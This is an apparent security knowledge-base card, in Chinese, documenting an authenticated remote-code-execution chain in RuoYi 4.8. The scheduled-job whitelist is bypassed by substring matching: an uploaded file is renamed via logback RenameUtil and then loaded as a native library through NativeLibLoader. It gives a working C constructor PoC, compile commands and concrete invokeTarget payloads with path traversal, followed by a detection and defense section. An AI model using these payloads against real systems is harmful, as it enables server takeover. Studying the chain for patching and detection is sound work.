---
id: web-java-rce-ruoyi-48-job-whitelist-substring-renameutil-nativelibloader
title: RuoYi 4.8 计划任务白名单正则子串绕过：上传文件名含 com.ruoyi.quartz.task 的库，经 logback RenameUtil.renameByCopying 改 .dylib 后 NativeLibLoader.loadLibrary 加载执行
type: scenario
domain: web
path: web/java/rce
technique: ruoyi-48-job-whitelist-substring-renameutil-nativelibloader-rce
tags:
- java
- ruoyi
- quartz
- rce
- whitelist-bypass
- file-upload
- logback
- jni
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-09'
updated: '2026-12-09'
affected_versions: RuoYi 4.8
verification:
  verified_by: verifier-V1015
  verified_at: '2026-12-09T23:08:25+08:00'
  notes: 已对照原文与关键图01/07/09/11/12/16/18/23/24/28/31/32核对：profile路径、协议/黑名单校验、ScheduleUtils.whiteList、JobInvokeUtil参数类型限制与反射调用、NativeLibLoader.loadLibrary公开静态方法、RenameUtil改名、NativeLibLoader载荷与计算器RCE截图均一致。注：白名单实际实现为containsIgnoreCase/CharSequenceUtils.regionMatches子串匹配，原文称正则，卡内沿用原文表述，利用原理（任意位置包含即可）不受影响。原文标题即RuoYi4.8，affected_versions=RuoYi 4.8依据成立；无CVE
url: /docs/web/java/rce/web-java-rce-ruoyi-48-job-whitelist-substring-renameutil-nativelibloader/
draft: false
kb_aliases:
- RuoYi 4.8 RCE
- 若依 4.8 计划任务 RCE
- 白名单正则子串绕过
- com.ruoyi.quartz.task 文件名
- RenameUtil renameByCopying
- NativeLibLoader.loadLibrary
- 计划任务加载 dylib
---

## 一句话结论

RuoYi 4.8 的计划任务校验只用正则检查调用目标字符串里「是否包含」白名单串 `com.ruoyi.quartz.task`（未锚定类名位置），因此可把该串放进参数路径：先上传一个文件名含 `com.ruoyi.quartz.task` 的文件，再用计划任务调用 `ch.qos.logback.core.rolling.helper.RenameUtil.renameByCopying(原路径, 目标.dylib)` 把上传文件改名，最后调用 `com.sun.glass.utils.NativeLibLoader.loadLibrary(无后缀路径)` 加载该 JNI 库，库构造函数在加载时执行命令——后台管理员权限即可 RCE。

## 原理

- **计划任务校验顺序**：`JobInvokeUtil` 先拒绝包含 `rmi`/`ldap`/`http` 协议关键字的调用目标，再拒绝黑名单类；随后做白名单判断——从调用目标里提取类名，用正则匹配白名单串 `com.ruoyi.quartz.task`。
- **白名单正则不锚定**：正则只要求整个 invokeTarget 字符串中出现 `com.ruoyi.quartz.task`，可以出现在参数（文件路径）里，而不是类名必须以该包开头；于是任意 public 类/方法都能被调用，只要参数里带上这个串。这是 4.8 与更早版本「单引号拆分协议」等绕过不同的新 bypass 点。
- **参数类型限制**：JobInvokeUtil 解析参数时只允许字符串/布尔/长整/浮点/整形，不能传对象；因此需要找「纯字符串参数 + 可造成危害」的 public 方法。
- **改名原语**：`ch.qos.logback.core.rolling.helper.RenameUtil.renameByCopying(String src, String dest)` 是 logback 在 classpath 中的公开方法，可把上传的 `.txt` 复制/改名为任意后缀；两个参数都是字符串，且类名不在黑名单。
- **JNI 加载原语**：`com.sun.glass.utils.NativeLibLoader.loadLibrary(String)` 是 JavaFX/glass 的公开静态方法，加载本地库并自动补平台后缀（macOS `.dylib`、Windows `.dll`、Linux `.so`）；JNI 库里的 `__attribute__((constructor))`（或 `JNI_OnLoad`）在加载时执行。该调用目标同样不在黑名单，且字符串参数里的上传路径满足白名单子串要求。
- **前提**：需要知道后台上传文件的实际路径（profile 目录），且运行环境 classpath 中存在 logback 与 `com.sun.glass.utils.NativeLibLoader`（JDK 8 自带 JavaFX 或 jfxrt 在 classpath）；库需按目标操作系统与架构编译。

## 触发条件

- 攻击者拥有 RuoYi 4.8 后台管理员权限（可使用计划任务与文件上传）。
- 已知/可推出上传目录（profile 文件路径），能把上传文件的完整路径写进 invokeTarget 参数。
- 运行环境 classpath 含 logback（RuoYi 默认依赖）与 `com.sun.glass.utils.NativeLibLoader`。
- 目标操作系统/架构与编译出的 JNI 库匹配（macOS 为 dylib，Windows 为 dll，Linux 为 so）。
- 计划任务校验仍是「正则包含白名单串」逻辑（4.8 版本）。

## 利用步骤

1. 编译 JNI 库：写一个带 `__attribute__((constructor))` 的 C 文件（加载即执行命令），按目标平台编译成 `.dylib`/`.dll`/`.so`。
2. 通过后台文件上传点上传该库（先以 `.txt` 等允许后缀保存），文件名包含 `com.ruoyi.quartz.task`，记录完整上传路径。
3. 新建计划任务，invokeTarget 调用 `RenameUtil.renameByCopying('<上传路径>.txt','<上传路径>.dylib')`，执行一次把文件改名为库后缀。
4. 新建/修改计划任务，invokeTarget 调用 `NativeLibLoader.loadLibrary('<上传路径去掉后缀>')`，执行任务触发加载。
5. JNI 构造函数执行命令（示例 `system("open -a calculator")`），完成 RCE。
6. 用后台上传目录/任务日志确认文件改名与加载结果。

## PoC

```c
#include <stdlib.h>
__attribute__ ((__constructor__)) void angel (void) {
    system("open -a calculator");   // 按目标系统替换命令
}
// macOS: gcc -arch x86_64 -shared -o 1.dylib calc.c
// Linux: gcc -shared -fPIC -o 1.so calc.c
```

```text
上传文件：com.ruoyi.quartz.task_20250425182743A001.txt
计划任务 invokeTarget 1：
ch.qos.logback.core.rolling.helper.RenameUtil.renameByCopying("/Users/Aecous/tmp/upload/2025/04/25/com.ruoyi.quartz.task_20250425182743A001.txt","/Users/Aecous/tmp/upload/2025/04/25/com.ruoyi.quartz.task_20250425182743A001.dylib")
计划任务 invokeTarget 2：
com.sun.glass.utils.NativeLibLoader.loadLibrary('../../../../../../../../../../../Users/Aecous/tmp/upload/2025/04/25/com.ruoyi.quartz.task_20250425182743A001')
```

注：上传路径、目录层级与库后缀按目标环境调整；NativeLibLoader 只接受无后缀路径并自动补平台后缀。

## 变体与关联

- 变体：改名原语可换其它 classpath 公开文件操作类；JNI 加载可换 `System.load`/`ClassLoader.loadLibrary` 或 `JNI_OnLoad`；白名单串放在其它字符串参数里同样成立；Windows 目标改编译 dll 并在构造函数中执行命令。
- 关联：[[web-java-rce-ruoyi-478-createtable-sqli-job-invoketarget-bypass]]（4.7.8 经 createTable SQL 注入改写 invoke_target）、[[web-java-rce-ruoyi-job-single-quote-protocol-blacklist-bypass-jndi]]（4.6.2–4.7.1 单引号拆协议黑名单）、[[web-java-framework-ruoyi-473-job-bean-jdbctemplate-arbitrary-sql]]（4.7.3 Bean 名绕过白名单）、[[web-java-rce-ruoyi-472-velocity-config-datasource-jndi]]（4.7.2 上传配置触发 JNDI）、[[web-java-rce-reflect-classloader-nativelibrary-load-dll-bypass-hooks]]（ClassLoader/NativeLibrary 反射加载本地库并与 RASP 绕过）、[[web-java-rce-jni-onload-export-load-time-exec]]（JNI_OnLoad 载入期执行）。
- 差异点：本卡是 4.8 特有的「白名单正则子串出现在参数路径」绕过，搭配 logback RenameUtil 改名 + JavaFX NativeLibLoader 加载，触发条件、绕过点与 PoC 与库内各版本 RuoYi 卡均不同；与 NativeLibLoader 通用卡相比，本卡给出的是计划任务反射调用入口与完整前置链。

## 检测与防御

- 代码修复：白名单改为锚定类名的精确匹配（如 `startsWith("com.ruoyi.quartz.task")` 且方法白名单固定），禁止参数中出现路径/协议/白名单串；黑名单补充 `RenameUtil`、`NativeLibLoader`、`ClassLoader`、`System.load` 等危险类/方法。
- 文件与上传：上传目录与可执行库目录分离、上传文件重命名为随机名且强制白名单扩展名；上传目录不可被任务参数引用（限制绝对路径）。
- 权限与运维：限制后台管理员数量与来源 IP；监控 `sys_job` 表 invoke_target 的变更与新增；对计划任务执行日志中的文件路径、协议关键字与类名做审计告警。
- 检测：invokeTarget 中出现 `com.ruoyi.quartz.task` 但类名不是该包下类、参数含上传目录路径；短时间内先改名后加载无后缀路径的任务对。
